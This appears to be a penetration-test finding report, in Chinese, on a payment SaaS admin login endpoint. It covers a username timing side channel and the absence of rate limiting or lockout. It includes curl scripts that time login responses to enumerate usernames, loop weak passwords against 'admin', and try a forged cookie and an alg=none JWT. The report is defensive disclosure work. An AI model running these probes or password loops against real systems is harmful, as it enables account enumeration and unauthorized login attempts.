# 支付 SaaS 后台 /_admin/v1/auth/login：用户名时间 oracle + 零限速/零锁定

## 一、结论

`POST /_admin/v1/auth/login` 在零凭据下同时暴露两个问题：

1. **用户名时间侧信道**：`username=admin` 的失败响应明显快于不存在的用户名（58.1–76.9 ms vs 92.9–115.4 ms），响应体逐字节相同（`401` / `151 B`），仅耗时可区分 → 可判定账号是否存在；
2. **认证防护缺失**：45 发（含 15 组常见弱口令）全部 `401/151B`，**无 `Set-Cookie`、无 `Retry-After`、无 `X-RateLimit`、零 `429`、零锁定** → 构成无限速在线口令验证面。

**边界**：会话校验本身正常。伪造 `cnc_admin_session` Cookie 或 `Authorization: Bearer`（含 `alg=none` JWT）一律 `401/164B "invalid or expired admin session"`；`GET /_admin/v1/keys?limit=1` 基线 `401/154B "admin session required"`。本条未取得任何后台数据。

## 二、前置条件

- 目标 `:8788` 可达（`:8789` 是 nginx/1.31.x 前置的**同一后端**，JSON 数据面逐字节相同，静态目录为更旧构建）；
- 零账号 / 零 Cookie / 零 Authorization；
- `curl 8.x`；**必须 `--noproxy '*'` 直连**：平台 mitm 代理会引入数百 ms 抖动，直接废掉时间判据（本类条目最常见的假阴性来源）；
- 串行、零并发；每组前 2–3 发丢弃以排除暖连接。

## 三、复现步骤

### 1) 基线：确认端点与失败形态

```bash
T='http://<host>:8788'
curl -sS --noproxy '*' -D - -o body.txt -X POST "$T/_admin/v1/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"zz_no_such_user_zz","password":"zz_wrong_pw"}'
wc -c body.txt
```

期望：`401`，`content-length: 151`；响应头无 `Set-Cookie` / `Retry-After` / `X-RateLimit`。

### 2) 用户名时间 oracle（min-of-N 采样）

```bash
T='http://<host>:8788'
probe(){ for i in $(seq 1 9); do
  curl -sS --noproxy '*' -o /dev/null -w '%{time_total}\n' \
    -X POST "$T/_admin/v1/auth/login" -H 'Content-Type: application/json' \
    -d "{\"username\":\"$1\",\"password\":\"zz_wrong_pw\"}"
done; }
probe admin          | tail -n 6 | sort -n | head -1
probe zz_not_exist_1 | tail -n 6 | sort -n | head -1
```

判据（本例实测）：`admin` 最小值落在 **58–77 ms**；不存在用户名最小值落在 **93–115 ms**，差值 ~35 ms 且可重复 → 用户名存在性 oracle。
注意方向：本实例「存在」更快，换目标时不要预设方向，只比较两组最小值是否稳定分离。

### 3) 零限速 / 零锁定验证

```bash
T='http://<host>:8788'
for p in admin admin123 123456 admin888 password Admin@123 qwe123 admin@123; do
  curl -sS --noproxy '*' -D hdr.txt -o body.txt -X POST "$T/_admin/v1/auth/login" \
    -H 'Content-Type: application/json' -d "{\"username\":\"admin\",\"password\":\"$p\"}"
  printf '%s | %s | %s | %sB\n' "$p" "$(head -1 hdr.txt | tr -d '\r')" \
    "$(grep -icE 'set-cookie|retry-after|x-ratelimit|429' hdr.txt)" "$(wc -c < body.txt)"
done
```

判据：全部 `401` + `151 B`，敏感头计数 0；连续 45 发后仍无 `429` 与账号锁定（口令尝试总量按任务授权上限控制）。

### 4) 阴性对照：会话伪造无效（必做，防误判）

```bash
T='http://<host>:8788'
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Cookie: cnc_admin_session=zz.fake.zz' "$T/_admin/v1/keys?limit=1"
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Authorization: Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.' \
  "$T/_admin/v1/keys?limit=1"
```

期望：均 `401` / `164 B` / `invalid or expired admin session`；正常基线 `401` / `154 B` / `admin session required`。

### 5) 8789 同后端确认

```bash
curl -sS --noproxy '*' "http://<host>:8789/api/v2/channels" -o c9.json
curl -sS --noproxy '*' "http://<host>:8788/api/v2/channels" -o c8.json
md5sum c8.json c9.json
```

判据：md5 相同（仅响应头多 `Server: nginx/1.31.x`）。

## 四、判据清单

1. `POST /_admin/v1/auth/login` 失败为固定 `401/151B`，无任何 `Set-Cookie`；
2. `admin` 组与不存在用户名组的 min-of-N 稳定分离（本例 ~35 ms，11 vs 12 发）；
3. 连续 45 发零 `429`、零锁定、无 `Retry-After`/`X-RateLimit`；
4. 伪造 Cookie/Bearer（含 alg=none）→ `401/164B`，说明会话层正常，问题在登录口；
5. `:8789` 与 `:8788` 业务 JSON md5 相同 → 同一后端双入口。

## 五、常见失败原因

- **走代理测时间**：mitm 代理抖动 100 ms–2 s，两组分布完全重叠 → 假阴性。必须 `--noproxy '*'`，必要时用 `python3` + `http.client` 直连。
- **只发 1–2 发**：首次含 DNS/TCP/TLS 建连开销，必须丢弃前 2–3 发，用 ≥5 发取最小值并交叉排列。
- **把 401 当失败**：登录失败本身就是本条成立的前提；要判的是时间差与「零限速」。
- **忽略 8789/8788 差异**：两端口静态构建不同（bundle 哈希/页面体积不同），只有业务 JSON 逐字节相同；不要跨端口套用静态资源结论。
- **直接上字典**：先做时间 oracle 与「零限速」举证即可定级；口令尝试量按授权上限控制。

## 六、影响边界

坐实：后台管理员用户名可枚举 + 登录口无任何反自动化控制（可无限速在线验证口令强度）。
不坐实：未破解任何口令、未取得任何会话、未读取后台数据。